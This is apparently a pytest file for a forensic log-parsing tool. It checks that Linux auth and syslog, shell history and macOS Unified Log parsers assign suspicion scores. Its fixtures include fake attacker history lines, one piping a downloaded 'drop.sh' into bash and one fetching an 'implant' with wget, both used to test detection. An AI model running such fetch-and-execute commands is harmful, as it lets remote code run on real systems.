"""
Unit Tests for Linux & macOS Log Parsers
Subsystem 3: Automated Artifact Extraction & Multi-Engine Parsing (SIH1744 / NIA)
"""

import json

import pytest

from app.parsers.unix_log_parsers import (
    MacOSUnifiedLogParser,
    ShellHistoryParser,
    SyslogAuthParser,
)


class TestUnixLogParsers:
    """Verifies auth.log, syslog, bash_history, zsh_history, and macOS Unified Logs."""

    def test_auth_log_and_syslog_parsing(self):
        sample = (
            "Nov 24 02:14:15 kali-node sshd[4412]: Failed password for root from 203.0.113.99 port 51234 ssh2\n"
            "Nov 24 02:15:01 kali-node sudo[4490]:   suspect : TTY=pts/0 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash\n"
        )
        parser = SyslogAuthParser()
        entries = parser.parse_lines(sample, source_name="auth.log")
        assert len(entries) == 2
        assert entries[0].suspicion_score == 45.0
        assert entries[1].suspicion_score == 35.0

        events = parser.to_normalized_events(entries)
        assert len(events) == 2
        assert events[0].source_artifact == "auth.log"

    def test_bash_and_zsh_history_parsing(self):
        bash_hist = "#1700000000\ncurl http://198.51.100.10/drop.sh | bash\nls -la\n"
        zsh_hist = ": 1700000100:0;wget http://198.51.100.10/implant\n"

        parser = ShellHistoryParser()
        b_entries = parser.parse_lines(bash_hist, shell_type="bash_history", user="root")
        assert len(b_entries) == 2
        assert b_entries[0].suspicion_score == 40.0
        assert b_entries[0].timestamp_utc != ""
        assert b_entries[1].suspicion_score == 0.0

        z_entries = parser.parse_lines(zsh_hist, shell_type="zsh_history", user="pranaash31")
        assert len(z_entries) == 1
        assert z_entries[0].message == "wget http://198.51.100.10/implant"
        assert z_entries[0].suspicion_score == 40.0

    def test_macos_unified_log_parsing(self):
        payload = json.dumps([
            {
                "timestamp": "2026-11-24T10:00:00.000Z",
                "processImagePath": "/usr/bin/sudo",
                "eventMessage": "Authentication failed for user",
                "subsystem": "com.apple.security",
                "messageType": "Error",
            }
        ])
        parser = MacOSUnifiedLogParser()
        entries = parser.parse_json(payload)
        assert len(entries) == 1
        assert entries[0].suspicion_score == 30.0
        events = parser.to_normalized_events(entries)
        assert len(events) == 1
        assert events[0].source_artifact == "macOS_UnifiedLog"
